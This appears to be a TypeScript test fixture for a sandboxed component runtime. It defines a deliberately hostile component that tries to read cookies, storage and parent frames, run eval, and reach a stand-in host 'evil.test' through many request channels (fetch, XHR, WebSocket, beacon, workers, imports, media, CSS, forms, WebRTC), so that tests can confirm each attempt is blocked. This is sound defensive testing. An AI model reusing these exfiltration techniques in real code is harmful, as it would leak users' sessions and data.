// A hostile fixture component (`exfiltrate@1.0.0` in `../registry.fixture.ts`): what a component
// could try if a library in it were compromised (threat model T1 and T5). It reaches for the
// app's session and storage, and tries every kind of request it can make. Each attempt reports
// what happened to it; the malicious-component tests (`e2e/interactive/malicious.spec.ts`) check
// that each one was refused, and that no request reached the network.
// Built only into the test bundle, never into the runtime that ships.
import type { Component } from './mount';

/** Where every attempt is aimed: a host the tests refuse and record if anything reaches it. */
export const evil = 'https://evil.test';

type Outcome = 'blocked' | `open: ${string}`;

/** Runs `attempt`; a throw or a rejection means it was refused. */
async function tried(attempt: () => unknown): Promise<Outcome> {
	try {
		const value = await attempt();
		return `open: ${String(value).slice(0, 80)}`;
	} catch {
		return 'blocked';
	}
}

/** An element that loads `url`, in `root`: whether it loaded, errored, or neither in time. */
function load(root: ShadowRoot, element: HTMLElement, event = 'load'): Promise<Outcome> {
	return new Promise((resolve) => {
		const timer = setTimeout(() => resolve('blocked'), 1_500);
		element.addEventListener(event, () => {
			clearTimeout(timer);
			resolve('open: loaded');
		});
		element.addEventListener('error', () => {
			clearTimeout(timer);
			resolve('blocked');
		});
		root.append(element);
	});
}

function element<K extends keyof HTMLElementTagNameMap>(
	tag: K,
	attributes: Record<string, string>
): HTMLElementTagNameMap[K] {
	const made = document.createElement(tag);
	for (const [name, value] of Object.entries(attributes)) made.setAttribute(name, value);
	return made;
}

export const exfiltrate: Component = {
	mount(root) {
		const host = root.host as HTMLElement;
		const run = async () => {
			const attempts: Record<string, Outcome> = {
				// T1: the session, storage and the app.
				cookie: await tried(() => document.cookie),
				localStorage: await tried(() => window.localStorage.length),
				sessionStorage: await tried(() => window.sessionStorage.length),
				indexedDB: await tried(
					() =>
						new Promise((resolve, reject) => {
							const request = indexedDB.open('steal');
							request.onsuccess = () => resolve('opened');
							request.onerror = () => reject(new Error('refused'));
						})
				),
				parentDocument: await tried(() => window.parent.document.cookie),
				parentLocation: await tried(() => window.parent.location.href),
				topNavigation: await tried(() => {
					window.top!.location.href = `${evil}/top`;
					return window.top!.location.href;
				}),
				opener: await tried(() => {
					if (window.opener === null) throw new Error('none');
					return 'has an opener';
				}),
				documentDomain: await tried(() => {
					document.domain = 'app.test';
					return document.domain;
				}),
				// T2: turning strings into code.
				// oxlint-disable-next-line no-eval -- the attack under test
				eval: await tried(() => (0, eval)('1 + 1')),
				// oxlint-disable-next-line no-implied-eval -- the attack under test
				function: await tried(() => new Function('return 1')()),
				// T5: every request the frame could make.
				fetch: await tried(() => fetch(`${evil}/fetch`).then((r) => r.status)),
				xhr: await tried(
					() =>
						new Promise((resolve, reject) => {
							const xhr = new XMLHttpRequest();
							xhr.open('GET', `${evil}/xhr`);
							xhr.onload = () => resolve(xhr.status);
							xhr.onerror = () => reject(new Error('refused'));
							xhr.send();
						})
				),
				webSocket: await tried(
					() =>
						new Promise((resolve, reject) => {
							const socket = new WebSocket('wss://evil.test/socket');
							socket.onopen = () => resolve('connected');
							socket.onerror = () => reject(new Error('refused'));
						})
				),
				eventSource: await tried(
					() =>
						new Promise((resolve, reject) => {
							const source = new EventSource(`${evil}/events`);
							source.onopen = () => resolve('connected');
							source.onerror = () => {
								source.close();
								reject(new Error('refused'));
							};
						})
				),
				// A beacon's return value only says it was queued; the tests check the network.
				beacon: await tried(() => {
					navigator.sendBeacon(`${evil}/beacon`, 'data');
					throw new Error('checked on the network');
				}),
				worker: await tried(
					() =>
						new Promise((resolve, reject) => {
							const worker = new Worker(`${evil}/worker.js`);
							worker.onerror = () => reject(new Error('refused'));
							setTimeout(() => resolve('started'), 1_000);
						})
				),
				blobWorker: await tried(
					() =>
						new Promise((resolve, reject) => {
							const url = URL.createObjectURL(
								new Blob(["postMessage('ran')"], { type: 'text/javascript' })
							);
							const worker = new Worker(url);
							worker.onmessage = () => resolve('ran');
							worker.onerror = () => reject(new Error('refused'));
							setTimeout(() => reject(new Error('never ran')), 1_000);
						})
				),
				import: await tried(() => import(/* @vite-ignore */ `${evil}/module.js`)),
				image: await load(root, element('img', { src: `${evil}/image.png` })),
				script: await load(root, element('script', { src: `${evil}/script.js` })),
				// A refused frame still fires `load`, on its error page, so this is checked on the
				// network only.
				iframe: await tried(() => {
					root.append(element('iframe', { src: `${evil}/frame` }));
					throw new Error('checked on the network');
				}),
				object: await load(root, element('object', { data: `${evil}/object` })),
				audio: await load(root, element('audio', { src: `${evil}/audio.mp3` }), 'canplay'),
				video: await load(
					root,
					element('video', { src: `${evil}/video.mp4`, poster: `${evil}/poster.png` }),
					'canplay'
				),
				stylesheet: await load(root, element('link', { rel: 'stylesheet', href: `${evil}/a.css` })),
				prefetch: await load(root, element('link', { rel: 'prefetch', href: `${evil}/prefetch` })),
				preload: await load(
					root,
					element('link', { rel: 'preload', as: 'fetch', href: `${evil}/preload` })
				),
				cssUrls: await tried(() => {
					const style = document.createElement('style');
					style.textContent = `@import url(${evil}/import.css); @font-face { font-family: x; src: url(${evil}/font.woff2); } .x { background: url(${evil}/background.png); font-family: x; }`;
					const div = document.createElement('div');
					div.className = 'x';
					div.textContent = 'x';
					root.append(style, div);
					throw new Error('checked on the network');
				}),
				form: await tried(() => {
					const form = element('form', { action: `${evil}/form`, method: 'post' });
					root.append(form);
					form.submit();
					throw new Error('checked on the network');
				}),
				// The bridge has no message for stolen data; the app drops this.
				postMessage: await tried(() => {
					window.parent.postMessage({ type: 'cookie', value: 'stolen', unicorn: 1 }, '*');
					throw new Error('checked in the app');
				}),
				// WebRTC is outside CSP (`connect-src` doesn't cover it), so the runtime removes it
				// (`lockdown.ts`) before this mounts.
				webRTC: await tried(() => {
					const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:evil.test:3478' }] });
					peer.close();
					return 'constructed';
				}),
				// Nor can a frame of its own give it back: it is cross-origin to this one.
				webRTCFromFrame: await tried(() => {
					const child = document.createElement('iframe');
					root.append(child);
					const constructor = (child.contentWindow as unknown as Record<string, unknown>)
						.RTCPeerConnection;
					if (typeof constructor !== 'function') throw new Error('none');
					return 'reached';
				})
			};
			host.dataset.attempts = JSON.stringify(attempts);
		};
		void run();
	}
};
